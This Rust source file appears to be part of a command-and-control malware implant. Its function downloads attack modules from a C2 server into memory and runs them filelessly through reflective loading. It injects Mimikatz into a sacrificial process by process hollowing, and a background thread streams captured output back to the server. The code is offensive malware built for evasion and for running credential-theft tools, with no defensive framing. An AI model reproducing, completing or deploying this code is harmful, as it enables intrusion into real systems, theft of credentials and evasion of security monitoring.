use log::{info, error};
use crate::comms::C2Client;
use crate::evasion::loader;

/// Reflective runner for modular tools. 
/// Downloads the tool from C2 directly into a memory buffer and executes it 
/// without ever touching the disk.
/// Reflective runner for modular tools. 
/// Downloads the tool from C2 directly into a memory buffer and executes it 
/// without ever touching the disk.
pub fn run_tool_reflective(client: &C2Client, agent_id: &str, tool_name: &str, tool_exe: &str, _args: &str) -> String {
    info!("[*] Invoking fileless module: {}", tool_name);
    
    // Status 1: Downloading
    let _ = client.shell_put_output(agent_id, &format!("[*] Downloading module '{}' into memory...\n", tool_name));

    // 1. Download module directly to memory (Vec<u8>)
    let data = match client.download_module(tool_exe) {
        Ok(bytes) => {
            let msg = format!("[+] Downloaded {} ({} bytes) successfully.\n", tool_name, bytes.len());
            info!("{}", msg);
            let _ = client.shell_put_output(agent_id, &msg);
            bytes
        }
        Err(e) => {
            let err = format!("[!] Failed to download module {}: {}\n", tool_name, e);
            error!("{}", err);
            return err;
        }
    };

    // Status 2: Loading/Executing
    let _ = client.shell_put_output(agent_id, &format!("[*] Reflectively loading '{}' (No disk footprint)...\n", tool_name));

    // Discovery Protocol: Arguments are now handled by Specter Protocol (IAT Hooking)
    // in loader.rs. No need for env vars which can cause crashes.

    // 2. Execute reflectively
    unsafe {
        let exec_result = if tool_name.to_lowercase() == "mimikatz" {
            // Use Fork & Run (Sacrificial Process) for unstable/noisy tools like Mimikatz
            let _ = client.shell_put_output(agent_id, &format!("[*] Fork & Run: Injecting '{}' into sacrificial process...\n", tool_name));
            crate::evasion::hollow::fork_and_run(&data, _args)
        } else {
            // Use standard in-process reflective Loader
            loader::reflective_execute(&data, true, _args)
        };

        match exec_result {
            Ok((msg, h_pipe)) => {
                info!("[+] {}: {}", tool_name, msg);
                
                if let Some(h_read) = h_pipe {
                    // Start Oracle Watcher thread to stream output
                    let agent_id_clone = agent_id.to_string();
                    let client_url = client.base_url.clone();
                    
                    std::thread::spawn(move || {
                        let watcher_client = C2Client::with_url(&client_url);
                        let _ = watcher_client.shell_put_output(&agent_id_clone, "[*] Oracle Watcher thread active. Capturing module output...\n");
                        let mut buffer = [0u8; 4096]; // Larger buffer for batching
                        let mut bytes_read = 0u32;
                        let mut accumulated_output = String::new();
                        let mut last_flush = std::time::Instant::now();
                        
                        // Read from pipe until it's closed (module finished) or error
                        while unsafe { windows_sys::Win32::Storage::FileSystem::ReadFile(
                            h_read,
                            buffer.as_mut_ptr() as _,
                            buffer.len() as u32,
                            &mut bytes_read,
                            std::ptr::null_mut()
                        ) } != 0 {
                            if bytes_read == 0 { break; }
                            
                            let chunk = String::from_utf8_lossy(&buffer[..bytes_read as usize]);
                            accumulated_output.push_str(&chunk);

                            // Flush criteria: >2KB or >100ms passed
                            if accumulated_output.len() > 2048 || last_flush.elapsed().as_millis() > 100 {
                                let _ = watcher_client.shell_put_output(&agent_id_clone, &accumulated_output);
                                accumulated_output.clear();
                                last_flush = std::time::Instant::now();
                            }
                            
                            // Prevent CPU pinning: yield briefly
                            std::thread::sleep(std::time::Duration::from_millis(10));
                        }
                        
                        // Final flush
                        if !accumulated_output.is_empty() {
                            let _ = watcher_client.shell_put_output(&agent_id_clone, &accumulated_output);
                        }
                        
                        unsafe { windows_sys::Win32::Foundation::CloseHandle(h_read); }
                    });
                }
                
                msg
            }
            Err(e) => {
                let err = format!("[!] {} execution failed: {}\n", tool_name, e);
                error!("{}", err);
                err
            }
        }
    }
}
